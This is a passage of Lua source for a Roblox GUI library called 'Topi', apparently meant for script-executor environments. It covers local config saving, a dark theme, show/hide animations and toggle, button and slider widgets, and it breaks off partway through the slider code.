local TweenService = game:GetService("TweenService")
local UIS = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")

local Library = {
	Options = {},
	Unloaded = false,
	UseFluentFont = true,
	FontId = "rbxassetid://12187365364",
	NoiseId = "rbxassetid://9968344227",
	FlowDuration = 0.4,
}

local Connections = {}
local Registry = {} -- dung cho o tim kiem
local function Connect(signal, fn)
	local c = signal:Connect(fn)
	table.insert(Connections, c)
	return c
end

local function SafeDestroy(inst)
	if not inst then return end
	pcall(function()
		if typeof(inst) == "Instance" then
			inst:Destroy()
		elseif type(inst) == "table" and type(inst.Destroy) == "function" then
			inst:Destroy()
		end
	end)
end

----------------------------------------------------------------------
-- Config (save / load) - file: Topi/<TenNguoiChoi>-Topi.json
----------------------------------------------------------------------
Library.ConfigFolder = "Topi"
Library.ConfigSuffix = "-Topi.json"
Library.AutoSave = true
Library.Settings = {}
local SavePending = false

local function HasFS()
	return type(writefile) == "function" and type(readfile) == "function"
		and type(isfolder) == "function" and type(makefolder) == "function"
end

function Library:GetConfigPath()
	local name = "Player"
	pcall(function() name = Players.LocalPlayer.Name end)
	return self.ConfigFolder .. "/" .. name .. self.ConfigSuffix
end

-- Doc file config vao Library.Settings (khong dong vao UI, dung de lay gia tri mac dinh luc tao element)
function Library:LoadConfig()
	if not HasFS() then return self.Settings end
	local ok, data = pcall(function()
		local path = self:GetConfigPath()
		if type(isfile) == "function" and not isfile(path) then return nil end
		return HttpService:JSONDecode(readfile(path))
	end)
	if ok and type(data) == "table" then
		self.Settings = data
	end
	return self.Settings
end

-- Ghi toan bo gia tri hien tai cua cac option ra file
function Library:SaveConfig()
	SavePending = false
	if not HasFS() then return false end
	local data = {}
	for k, v in pairs(self.Settings) do data[tostring(k)] = v end
	for idx, o in pairs(self.Options) do
		if o.Value ~= nil then
			if o.Type == "Dropdown" and o.Multi then
				local list = {}
				local src = (o.ClickOrder and o.Order) or o.Values
				for _, v in ipairs(src) do
					if o.Value[v] then table.insert(list, v) end
				end
				data[tostring(idx)] = list
			else
				data[tostring(idx)] = o.Value
			end
		end
	end
	self.Settings = data
	local ok = pcall(function()
		if not isfolder(self.ConfigFolder) then makefolder(self.ConfigFolder) end
		writefile(self:GetConfigPath(), HttpService:JSONEncode(data))
	end)
	return ok
end

-- Doc lai file va ap len cac option dang co (kich callback)
function Library:ApplyConfig()
	self:LoadConfig()
	for idx, o in pairs(self.Options) do
		local v = self.Settings[tostring(idx)]
		if v ~= nil and o.SetValue then
			pcall(function()
				if o.Type == "Slider" then o:SetValue(v, false, true) else o:SetValue(v) end
			end)
		end
	end
end

function Library:DeleteConfig()
	self.Settings = {}
	if HasFS() and type(isfile) == "function" and type(delfile) == "function" then
		pcall(function()
			local path = self:GetConfigPath()
			if isfile(path) then delfile(path) end
		end)
	end
end

-- Gom nhieu thay doi lien tiep thanh 1 lan ghi file
function Library:_QueueSave()
	if SavePending or self.Unloaded or not self.AutoSave then return end
	SavePending = true
	task.delay(0.6, function()
		if SavePending and not Library.Unloaded then Library:SaveConfig() end
	end)
end

local function ConfigValue(idx)
	return Library.Settings[tostring(idx)]
end

Library:LoadConfig()

----------------------------------------------------------------------
-- Theme (Fluent Dark) - giu nguyen mau goc
----------------------------------------------------------------------
local Theme = {
	Accent = Color3.fromRGB(96, 205, 255),
	AcrylicBorder = Color3.fromRGB(90, 90, 90),
	GradientA = Color3.fromRGB(60, 60, 60),
	GradientB = Color3.fromRGB(40, 40, 40),
	TitleBarLine = Color3.fromRGB(75, 75, 75),
	Text = Color3.fromRGB(240, 240, 240),
	SubText = Color3.fromRGB(170, 170, 170),
	Element = Color3.fromRGB(120, 120, 120),
	ElementBorder = Color3.fromRGB(35, 35, 35),
	InElementBorder = Color3.fromRGB(90, 90, 90),
	ToggleOff = Color3.fromRGB(255, 255, 255),
	ToggleOn = Color3.fromRGB(96, 205, 255),
	ToggleStroke = Color3.fromRGB(167, 167, 167),
	SliderRail = Color3.fromRGB(120, 120, 120),
	Input = Color3.fromRGB(160, 160, 160),
	InputFocused = Color3.fromRGB(10, 10, 10),
	InputIndicator = Color3.fromRGB(150, 150, 150),
	DropdownHolder = Color3.fromRGB(45, 45, 45),
	DropdownBorder = Color3.fromRGB(35, 35, 35),
}

----------------------------------------------------------------------
-- Helpers
----------------------------------------------------------------------
local FontCache = {}
local function GetFont(weight)
	weight = weight or Enum.FontWeight.Regular
	if not FontCache[weight] then
		local f
		if Library.UseFluentFont then
			local ok, res = pcall(Font.new, Library.FontId, weight, Enum.FontStyle.Normal)
			if ok then f = res end
		end
		FontCache[weight] = f or Font.fromEnum(Enum.Font.GothamMedium)
	end
	return FontCache[weight]
end

local function Create(class, props, children)
	local inst = Instance.new(class)
	local parent
	for k, v in pairs(props or {}) do
		if k == "Parent" then parent = v else inst[k] = v end
	end
	for _, c in ipairs(children or {}) do c.Parent = inst end
	if parent then inst.Parent = parent end
	return inst
end

local function Corner(r) return Create("UICorner", { CornerRadius = UDim.new(0, r) }) end
local function Round() return Create("UICorner", { CornerRadius = UDim.new(1, 0) }) end
local function Stroke(color, thickness, transparency)
	return Create("UIStroke", {
		Color = color, Thickness = thickness or 1, Transparency = transparency or 0,
		ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
	})
end

Library.GraphicsLevel = 10
Library.PerformanceMode = false
local function ReadGraphicsLevel()
	local ok, level = pcall(function()
		local settings = UserSettings():GetService("UserGameSettings")
		local saved = settings.SavedQualityLevel
		if saved == Enum.SavedQualitySetting.Automatic then
			local actual = settings.QualityLevel
			return tonumber(tostring(actual):match("(%d+)")) or 10
		end
		return tonumber(tostring(saved):match("QualityLevel(%d+)")) or 10
	end)
	return ok and math.clamp(level, 1, 10) or 10
end

local function Tween(inst, t, props)
	if Library.PerformanceMode then
		for k, v in pairs(props) do pcall(function() inst[k] = v end) end
		local dummy = { PlaybackState = Enum.PlaybackState.Completed, Completed = { Connect = function(_, fn) task.defer(fn) end }, Cancel = function() end }
		return dummy
	end
	local tw = TweenService:Create(inst, TweenInfo.new(t, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), props)
	tw:Play()
	return tw
end

local function TweenS(inst, t, style, dir, props)
	if Library.PerformanceMode then
		for k, v in pairs(props) do pcall(function() inst[k] = v end) end
		local dummy = { PlaybackState = Enum.PlaybackState.Completed, Completed = { Connect = function(_, fn) task.defer(fn) end }, Cancel = function() end }
		return dummy
	end
	local tw = TweenService:Create(inst, TweenInfo.new(t, style, dir), props)
	tw:Play()
	return tw
end

local function NewLabel(parent, text, size, weight, color, transparency, extra)
	local props = {
		Parent = parent, BackgroundTransparency = 1, BorderSizePixel = 0,
		Text = text or "", TextSize = size or 13, FontFace = GetFont(weight),
		TextColor3 = color or Theme.Text, TextTransparency = transparency or 0,
		TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center,
		TextWrapped = true, AutomaticSize = Enum.AutomaticSize.Y, Size = UDim2.new(1, 0, 0, 0),
	}
	for k, v in pairs(extra or {}) do props[k] = v end
	return Create("TextLabel", props)
end

local function DrawX(parent, len, color)
	for _, rot in ipairs({ 45, -45 }) do
		Create("Frame", {
			Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromOffset(len, 1), Rotation = rot, BackgroundColor3 = color or Theme.Text, BorderSizePixel = 0,
		})
	end
end

local function DrawMaximize(parent, size, color)
	Create("Frame", {
		Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromOffset(size, size), BackgroundTransparency = 1, BorderSizePixel = 0,
	}, { Stroke(color or Theme.Text, 1.5, 0) })
end

local function DrawRestore(parent, size, color)
	Create("Frame", {
		Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 2, 0.5, -2),
		Size = UDim2.fromOffset(size, size), BackgroundTransparency = 1, BorderSizePixel = 0,
	}, { Stroke(color or Theme.Text, 1.5, 0.5) })
	Create("Frame", {
		Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, -2, 0.5, 2),
		Size = UDim2.fromOffset(size, size), BackgroundTransparency = 1, BorderSizePixel = 0, ZIndex = 2,
	}, { Stroke(color or Theme.Text, 1.5, 0) })
end

local function DrawSearch(parent, color)
	Create("Frame", {
		Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, -1.5, 0.5, -1.5),
		Size = UDim2.fromOffset(10, 10), BackgroundTransparency = 1, BorderSizePixel = 0,
	}, { Round(), Stroke(color or Theme.Text, 1.5, 0) })
	Create("Frame", {
		Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 4.5, 0.5, 4.5),
		Size = UDim2.fromOffset(6, 1.5), Rotation = 45, BackgroundColor3 = color or Theme.Text, BorderSizePixel = 0,
	})
end

local function GetGuiParent()
	local ok, h = pcall(function() return gethui and gethui() end)
	if ok and h then return h end
	local ok2 = pcall(function() return game:GetService("CoreGui"):GetChildren() end)
	if ok2 then return game:GetService("CoreGui") end
	return Players.LocalPlayer:WaitForChild("PlayerGui")
end

-- Chay lai script: xoa UI cu truoc khi tao UI moi
do
	local env = (type(getgenv) == "function" and getgenv()) or _G
	local old = env.__TopiUI_Instance
	if type(old) == "table" and old ~= Library and type(old._FinalUnload) == "function" then
		pcall(function() old:_FinalUnload() end)
	end
	-- quet them GUI con sot (ban lib cu chua co registry / unload loi)
	pcall(function()
		for _, g in ipairs(GetGuiParent():GetChildren()) do
			if g:IsA("ScreenGui") and g.Name:sub(1, 7) == "TopiUI_" then g:Destroy() end
		end
	end)
	env.__TopiUI_Instance = Library
end

local Gui
local function GetGui()
	if Gui and Gui.Parent then return Gui end
	Gui = Create("ScreenGui", {
		Name = "TopiUI_" .. HttpService:GenerateGUID(false):sub(1, 8),
		ResetOnSpawn = false, IgnoreGuiInset = true,
		ZIndexBehavior = Enum.ZIndexBehavior.Sibling, DisplayOrder = 999,
	})
	Gui.Parent = GetGuiParent()
	return Gui
end

----------------------------------------------------------------------
-- Flow animation (UI <-> nut toggle, kieu giot nuoc hut vao / nha ra)
----------------------------------------------------------------------
local FlowAnim = {}
FlowAnim.__index = FlowAnim

-- Giot nuoc nho bay giua UI va toggle
local function Droplet(from, to, delay, dur, size, onArrive, fadeOut)
	task.delay(delay, function()
		if Library.Unloaded then return end
		local gui = GetGui()
		local d = Create("Frame", {
			Parent = gui, AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromOffset(from.X, from.Y), Size = UDim2.fromOffset(2, 2),
			BackgroundColor3 = Color3.new(1, 1, 1), BackgroundTransparency = 1, BorderSizePixel = 0, ZIndex = 140,
		}, { Round(), Stroke(Theme.Accent, 1.5, 1) })
		local st = d:FindFirstChildOfClass("UIStroke")
		TweenS(d, 0.14, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
			Size = UDim2.fromOffset(size, size), BackgroundTransparency = 0.7,
		})
		TweenS(st, 0.14, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 0.2 })
		task.delay(0.1, function()
			if not d.Parent then return end
			local goal = { Position = UDim2.fromOffset(to.X, to.Y) }
			if not fadeOut then goal.Size = UDim2.fromOffset(4, 4) end
			local t = TweenS(d, dur, Enum.EasingStyle.Quad, Enum.EasingDirection.InOut, goal)
			t.Completed:Connect(function()
				if fadeOut and d.Parent then
					TweenS(d, 0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { BackgroundTransparency = 1 })
					TweenS(st, 0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 1 })
					task.delay(0.22, function() SafeDestroy(d) end)
				else
					SafeDestroy(d)
				end
				if onArrive then onArrive() end
			end)
		end)
	end)
end

function FlowAnim.new(window, toggleInst, toggleScale)
	return setmetatable({
		Window = window,
		Toggle = toggleInst,
		Scale = toggleScale,
		Playing = false, -- chi mang tinh thong tin: dang co animation chay (KHONG chan an/hien nua)
		Locked = false,  -- chi dung cho intro: khoa an/hien trong luc intro chay
		_tok = 0,        -- token: moi lan Hide/Show moi se vo hieu hoa animation cu
		_tw = {},        -- cac tween cua Hide/Show dang chay
		_full = true,    -- true = Main dang o size/pos tu nhien (chua bi thu nho ve toggle)
	}, FlowAnim)
end

-- Huy animation Hide/Show dang chay (tween dung tai cho, callback cu bi bo qua)
function FlowAnim:_Cancel()
	self._tok = self._tok + 1
	for _, t in ipairs(self._tw) do
		pcall(function() t:Cancel() end)
	end
	table.clear(self._tw)
	return self._tok
end

function FlowAnim:_Play(inst, info, props)
	local t = TweenService:Create(inst, info, props)
	table.insert(self._tw, t)
	t:Play()
	return t
end

function FlowAnim:_TogglePos()
	local gui = GetGui()
	local tp = self.Toggle.AbsolutePosition
	local ts = self.Toggle.AbsoluteSize
	local gp = gui.AbsolutePosition
	return Vector2.new(tp.X + ts.X / 2 - gp.X, tp.Y + ts.Y / 2 - gp.Y), ts
end

-- Toggle phong len roi nay lai (giot nuoc nhap vao)
function FlowAnim:_Pulse(amount)
	local s = self.Scale
	if not s or not s.Parent then return end
	TweenS(s, 0.12, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Scale = amount })
	task.delay(0.12, function()
		if s.Parent then
			TweenS(s, 0.45, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
		end
	end)
end

-- Vong song lan ra tu toggle
function FlowAnim:_Ripple()
	-- [VA 2] khong tao GUI moi sau khi Unload
	if Library.Unloaded then return end
	local gui = GetGui()
	local c, ts = self:_TogglePos()
	local r = Create("Frame", {
		Parent = gui, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromOffset(c.X, c.Y),
		Size = UDim2.fromOffset(ts.X, ts.X), BackgroundTransparency = 1, BorderSizePixel = 0, ZIndex = 99,
	}, { Round(), Stroke(Theme.Accent, 2, 0.1) })
	TweenS(r, 0.55, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(ts.X * 1.9, ts.X * 1.9) })
	TweenS(r:FindFirstChildOfClass("UIStroke"), 0.55, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 1 })
	task.delay(0.6, function() SafeDestroy(r) end)
end

function FlowAnim:Hide(onDone)
	local W = self.Window
	local main = W.Main
	if not main.Parent then return end
	if Library.PerformanceMode then
		self:_Cancel()
		self.Playing, self._full = false, true
		main.Visible = false
		main.Size, main.Position = W._hideSize or main.Size, W._hidePos or main.Position
		main.GroupTransparency = 0
		W._corner.CornerRadius = UDim.new(0, 8)
		if onDone then onDone() end
		return
	end

	-- nhan lien tuc van duoc: huy animation dang chay, bat dau ngay tu trang thai hien tai
	local tok = self:_Cancel()
	self.Playing = true

	local gui = GetGui()
	-- chi luu size/pos goc khi Main dang o trang thai tu nhien (khong luu gia tri giua chung animation)
	if self._full then
		W._hideSize, W._hidePos = main.Size, main.Position
		self._full = false
	end

	local ms = main.AbsoluteSize
	local mp = main.AbsolutePosition - gui.AbsolutePosition
	local tc, ts = self:_TogglePos()
	local d = math.min(ts.X, ts.Y)
	local sc = W._uiScale and W._uiScale.Scale or 1
	local dur = Library.FlowDuration + 0.15

	-- cac giot nuoc bay vao toggle
	for i = 1, 3 do
		local from = Vector2.new(mp.X + ms.X * (0.2 + 0.6 * math.random()), mp.Y + ms.Y * (0.2 + 0.6 * math.random()))
		Droplet(from, tc, (i - 1) * 0.07, 0.42, math.random(14, 22), function() self:_Pulse(1.12) end, false)
	end

	task.delay(0.12, function()
		if tok ~= self._tok then return end -- da co lan an/hien moi de len
		if Library.Unloaded or not main.Parent then
			self.Playing = false
			if onDone then onDone() end
			return
		end
		local info = TweenInfo.new(dur, Enum.EasingStyle.Back, Enum.EasingDirection.In)
		local t = self:_Play(main, info, {
			Size = UDim2.fromOffset(d / sc, d / sc),
			Position = UDim2.fromOffset(tc.X, tc.Y),
		})
		self:_Play(W._corner, info, { CornerRadius = UDim.new(0, d / 2 / sc) })
		self:_Play(main, TweenInfo.new(dur * 0.85, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
			GroupTransparency = 1,
		})
		t.Completed:Connect(function()
			if tok ~= self._tok then return end -- bi huy / bi de len
			-- [VA 2] UI da bi Unload trong luc animation chay
			if Library.Unloaded then
				self.Playing = false
				return
			end
			if main.Parent then
				main.Visible = false
				main.Size = W._hideSize
				main.Position = W._hidePos
				W._corner.CornerRadius = UDim.new(0, 8)
			end
			self._full = true
			self:_Ripple()
			self:_Pulse(1.28)
			task.delay(0.2, function()
				if tok ~= self._tok then return end
				self.Playing = false
				if onDone then onDone() end
			end)
		end)
	end)
end

function FlowAnim:Show(onDone)
	local W = self.Window
	local main = W.Main
	if not main.Parent then return end
	if Library.PerformanceMode then
		self:_Cancel()
		self.Playing, self._full = false, true
		main.Size, main.Position = W._hideSize or main.Size, W._hidePos or main.Position
		main.GroupTransparency = 0
		W._corner.CornerRadius = UDim.new(0, 8)
		main.Visible = true
		if onDone then onDone() end
		return
	end

	-- nhan lien tuc van duoc: huy animation dang chay, bat dau ngay tu trang thai hien tai
	local tok = self:_Cancel()
	self.Playing = true

	local gui = GetGui()
	local tc, ts = self:_TogglePos()
	local d = math.min(ts.X, ts.Y)
	local sc = W._uiScale and W._uiScale.Scale or 1

	-- Main dang o trang thai tu nhien thi lay size/pos hien tai lam goc
	if self._full then
		W._hideSize, W._hidePos = main.Size, main.Position
	end
	local size = W._hideSize or main.Size
	local pos = W._hidePos or main.Position
	local ga = gui.AbsoluteSize
	local center = Vector2.new(pos.X.Scale * ga.X + pos.X.Offset, pos.Y.Scale * ga.Y + pos.Y.Offset)
	local dur = Library.FlowDuration + 0.2

	-- chi dua ve dang "giot nuoc" khi UI dang an hoan toan; neu dang giua chung Hide thi bung tiep tu cho do
	if not main.Visible then
		main.Size = UDim2.fromOffset(d / sc, d / sc)
		main.Position = UDim2.fromOffset(tc.X, tc.Y)
		main.GroupTransparency = 1
		W._corner.CornerRadius = UDim.new(0, d / 2 / sc)
		main.Visible = true
	end
	self._full = false

	self:_Pulse(1.22)
	self:_Ripple()

	-- giot nuoc bay ra tu toggle
	local sx = (size.X.Offset > 0 and size.X.Offset or 580) * sc
	local sy = (size.Y.Offset > 0 and size.Y.Offset or 460) * sc
	for i = 1, 3 do
		local to = Vector2.new(center.X + (math.random() - 0.5) * sx * 0.6, center.Y + (math.random() - 0.5) * sy * 0.6)
		Droplet(tc, to, (i - 1) * 0.06, 0.4, math.random(12, 20), nil, true)
	end

	task.delay(0.1, function()
		if tok ~= self._tok then return end -- da co lan an/hien moi de len
		if Library.Unloaded or not main.Parent then
			self.Playing = false
			return
		end
		local info = TweenInfo.new(dur, Enum.EasingStyle.Back, Enum.EasingDirection.Out)
		local t = self:_Play(main, info, { Size = size, Position = pos })
		self:_Play(W._corner, info, { CornerRadius = UDim.new(0, 8) })
		self:_Play(main, TweenInfo.new(dur * 0.6, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
			GroupTransparency = 0,
		})
		t.Completed:Connect(function()
			if tok ~= self._tok then return end -- bi huy / bi de len
			self._full = true
			self.Playing = false
			if onDone then onDone() end
		end)
	end)
end

----------------------------------------------------------------------
-- Option object
----------------------------------------------------------------------
local function NewOption(kind, cfg)
	local o = { Type = kind, Callback = cfg.Callback, Changed = {} }
	function o:OnChanged(fn) table.insert(self.Changed, fn) end
	return o
end

local function Fire(o, ...)
	if o.Callback then task.spawn(o.Callback, ...) end
	for _, f in ipairs(o.Changed) do task.spawn(f, ...) end
	if o.Idx ~= nil then Library:_QueueSave() end
end

----------------------------------------------------------------------
-- Element base
----------------------------------------------------------------------
-- Thu tu hien thi co dinh cho moi container (de co the nhac element ra / tra lai dung cho khi tim kiem)
local function NextOrder(parent)
	local n = (parent:GetAttribute("_n") or 0) + 1
	parent:SetAttribute("_n", n)
	return n
end

-- Tim ten + so thu tu cua tab chua element nay
local function TabInfo(inst)
	local p = inst
	while p do
		local t = p:GetAttribute("TabTitle")
		if t then return t, p:GetAttribute("TabIndex") or 0 end
		p = p.Parent
	end
	return "", 0
end

local function Element(parent, title, desc, rightW, icon)
	local order = NextOrder(parent)
	local el = Create("Frame", {
		Parent = parent, Size = UDim2.new(1, 0, 0, 34), AutomaticSize = Enum.AutomaticSize.Y, LayoutOrder = order,
		BackgroundColor3 = Theme.Element, BackgroundTransparency = 0.87, BorderSizePixel = 0,
	}, { Corner(6), Stroke(Theme.ElementBorder, 1, 0.5) })

	local leftPad = 12
	if icon and icon ~= "" then
		if tonumber(icon) then icon = "rbxassetid://" .. icon end
		Create("ImageLabel", {
			Parent = el, AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 12, 0.5, 0),
			Size = UDim2.fromOffset(18, 18), BackgroundTransparency = 1, Image = icon, ImageColor3 = Theme.Text,
		})
		leftPad = 42
	end

	local holder = Create("Frame", {
		Parent = el, Position = UDim2.fromOffset(leftPad, 0),
		Size = UDim2.new(1, -(leftPad + 12 + (rightW or 0)), 0, 0), AutomaticSize = Enum.AutomaticSize.Y,
		BackgroundTransparency = 1,
	}, {
		Create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 2) }),
		Create("UIPadding", { PaddingTop = UDim.new(0, 10), PaddingBottom = UDim.new(0, 10) }),
	})
	local titleLbl = NewLabel(holder, title or "", 13, Enum.FontWeight.Regular, Theme.Text, 0, { LayoutOrder = 1 })
	local descLbl = NewLabel(holder, desc or "", 11, Enum.FontWeight.Regular, Theme.Text, 0.4, {
		LayoutOrder = 2, Visible = (desc ~= nil and desc ~= ""),
	})
	local tabTitle, tabIdx = TabInfo(parent)
	table.insert(Registry, {
		el = el, parent = parent, order = order,
		title = title or "", desc = desc or "",
		tabTitle = tabTitle, tabIdx = tabIdx, idx = #Registry + 1,
	})
	return el, titleLbl, descLbl, holder
end

local function HitOverlay(el, onClick, onDown, onUp, onLeave)
	local hit = Create("TextButton", {
		Parent = el, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "",
		AutoButtonColor = false, BorderSizePixel = 0, ZIndex = 10,
	})
	Connect(hit.MouseEnter, function() Tween(el, 0.1, { BackgroundTransparency = 0.83 }) end)
	Connect(hit.MouseLeave, function()
		Tween(el, 0.1, { BackgroundTransparency = 0.87 })
		if onLeave then onLeave() end
	end)
	Connect(hit.MouseButton1Down, function()
		Tween(el, 0.1, { BackgroundTransparency = 0.9 })
		if onDown then onDown() end
	end)
	Connect(hit.MouseButton1Up, function()
		Tween(el, 0.1, { BackgroundTransparency = 0.83 })
		if onUp then onUp() end
	end)
	Connect(hit.MouseButton1Click, onClick)
	return hit
end

----------------------------------------------------------------------
-- Elements mixin
----------------------------------------------------------------------
local Elements = {}
Elements.__index = Elements

function Elements:AddParagraph(cfg)
	local el, t, d = Element(self.Container, cfg.Title, cfg.Content or "", 0, cfg.Icon)
	d.Visible = true
	d.TextTransparency = 0.3
	local P = {}
	function P:SetTitle(v) t.Text = v end
	function P:SetDesc(v) d.Text = v end
	return P
end

-- BUTTON: vong vien "kinh" hien ra khi nhan giu, xung vong lan ra khi click
function Elements:AddButton(cfg)
	local el = Element(self.Container, cfg.Title, cfg.Description, 104, cfg.Icon)
	local button = Create("TextButton", {
		Parent = el, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -12, 0.5, 0),
		Size = UDim2.fromOffset(88, 27), BackgroundColor3 = Theme.Accent, BackgroundTransparency = 0.82,
		Text = cfg.ButtonText or "Run", TextColor3 = Theme.Text, TextSize = 12, FontFace = GetFont(),
		AutoButtonColor = false, BorderSizePixel = 0, ZIndex = 11,
	}, { Corner(7), Stroke(Theme.Accent, 1, 0.45) })
	local scale = Create("UIScale", { Parent = button, Scale = 1 })
	Connect(button.MouseEnter, function() Tween(button, 0.12, { BackgroundTransparency = 0.68 }) end)
	Connect(button.MouseLeave, function() Tween(button, 0.16, { BackgroundTransparency = 0.82 }) end)
	Connect(button.MouseButton1Down, function()
		if not Library.PerformanceMode then
			TweenS(scale, 0.12, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 0.94 })
			Tween(button, 0.1, { BackgroundTransparency = 0.52 })
		end
	end)
	Connect(button.MouseButton1Up, function()
		TweenS(scale, 0.2, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
		Tween(button, 0.14, { BackgroundTransparency = 0.68 })
	end)
	Connect(button.MouseButton1Click, function() if cfg.Callback then task.spawn(cfg.Callback) end end)
	return { Button = button }
end

function Elements:AddToggle(idx, cfg)
	local T = NewOption("Toggle", cfg)
	T.Value = false
	local el = Element(self.Container, cfg.Title, cfg.Description, 56, cfg.Icon)
	local track = Create("Frame", {
		Parent = el, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -12, 0.5, 0),
		Size = UDim2.fromOffset(40, 20), BackgroundColor3 = Theme.Accent, BackgroundTransparency = 1, BorderSizePixel = 0,
	}, { Round() })
	local stroke = Stroke(Theme.ToggleStroke, 1, 0)
	stroke.Parent = track
	local knob = Create("Frame", {
		Parent = track, AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 4, 0.5, 0),
		Size = UDim2.fromOffset(12, 12), BackgroundColor3 = Theme.ToggleOff, BorderSizePixel = 0,
	}, { Round() })

	local function Visual(instant)
		local on = T.Value
		local x = on and 24 or 4
		local col = on and Theme.ToggleOn or Theme.ToggleOff
		if Library.PerformanceMode then
			track.BackgroundTransparency = on and 0 or 1
			stroke.Color = on and Theme.Accent or Theme.ToggleStroke
			knob.Position = UDim2.new(0, x, 0.5, 0)
			knob.Size = UDim2.fromOffset(12, 12)
			knob.BackgroundColor3 = col
			return
		end
		if instant then
			track.BackgroundTransparency = on and 0 or 1
			stroke.Color = on and Theme.Accent or Theme.ToggleStroke
			knob.Position = UDim2.new(0, x, 0.5, 0)
			knob.Size = UDim2.fromOffset(12, 12)
			knob.BackgroundColor3 = col
			return
		end
		Tween(track, 0.2, { BackgroundTransparency = on and 0 or 1 })
		Tween(stroke, 0.2, { Color = on and Theme.Accent or Theme.ToggleStroke })
		-- keo dai khi truot, sau do co lai (dan hoi)
		TweenS(knob, 0.12, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(17, 14) })
		TweenS(knob, 0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
			Position = UDim2.new(0, x, 0.5, 0), BackgroundColor3 = col,
		})
		task.delay(0.12, function()
			if knob.Parent then
				TweenS(knob, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(12, 12) })
			end
		end)
	end

	function T:SetValue(v, force)
		v = v and true or false
		if v == self.Value and not force then return end
		self.Value = v
		Visual(force == true and not T._ready)
		Fire(self, v)
	end

	local function Rest()
		TweenS(knob, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
			Size = UDim2.fromOffset(12, 12), Position = UDim2.new(0, T.Value and 24 or 4, 0.5, 0),
		})
	end

	local toggleHit = Create("TextButton", {
		Parent = track, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "",
		AutoButtonColor = false, BorderSizePixel = 0, ZIndex = 12,
	})
	Connect(toggleHit.MouseButton1Click, function() T:SetValue(not T.Value) end)
	Connect(toggleHit.MouseButton1Down, function()
		if not Library.PerformanceMode then
			TweenS(knob, 0.16, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
				Size = UDim2.fromOffset(18, 14), Position = UDim2.new(0, T.Value and 18 or 4, 0.5, 0),
			})
		end
	end)
	Connect(toggleHit.MouseButton1Up, Rest)
	Connect(toggleHit.MouseLeave, Rest)

	local saved = ConfigValue(idx)
	if type(saved) ~= "boolean" then saved = cfg.Default or false end
	T:SetValue(saved, true)
	T._ready = true
	T.Idx = idx
	Library.Options[idx] = T
	return T
end

-- SLIDER: nut to len + vong sang khi keo, thanh fill chay muot
function Elements:AddSlider(idx, cfg)
	local S = NewOption("Slider", cfg)
	S.Min, S.Max, S.Rounding = cfg.Min or 0, cfg.Max or 100, cfg.Rounding or 0
	S.Value = S.Min
	local suffix = cfg.Suffix or ""
	local el, _, _, holder = Element(self.Container, cfg.Title, cfg.Description, 0, cfg.Icon)

	local row = Create("Frame", {
		Parent = holder, LayoutOrder = 3, Size = UDim2.new(1, 0, 0, 24), BackgroundTransparency = 1,
	})
	local editing = false
	-- O so: bam vao de nhap gia tri tuy chon
	local valLbl = Create("TextBox", {
		Parent = row, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, 0, 0.5, 0),
		Size = UDim2.new(0, 52, 0, 22), BackgroundColor3 = Theme.Input, BackgroundTransparency = 1,
		BorderSizePixel = 0, Text = "", ClearTextOnFocus = false, TextSize = 12, FontFace = GetFont(),
		TextColor3 = Theme.Text, TextTransparency = 0.2, TextXAlignment = Enum.TextXAlignment.Center,
		ClipsDescendants = true,
	}, { Corner(5), Stroke(Theme.Accent, 1, 1) })
	local valStroke = valLbl:FindFirstChildOfClass("UIStroke")
	local rail = Create("Frame", {
		Parent = row, Size = UDim2.new(1, -58, 1, 0), BackgroundTransparency = 1,
	})
	local line = Create("Frame", {
		Parent = rail, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.new(1, -10, 0, 2), BackgroundColor3 = Theme.SliderRail, BorderSizePixel = 0,
	}, { Round() })
	local fill = Create("Frame", {
		Parent = line, Size = UDim2.new(0, 0, 1, 0), BackgroundColor3 = Theme.Accent, BorderSizePixel = 0,
	}, { Round() })
	local dot = Create("Frame", {
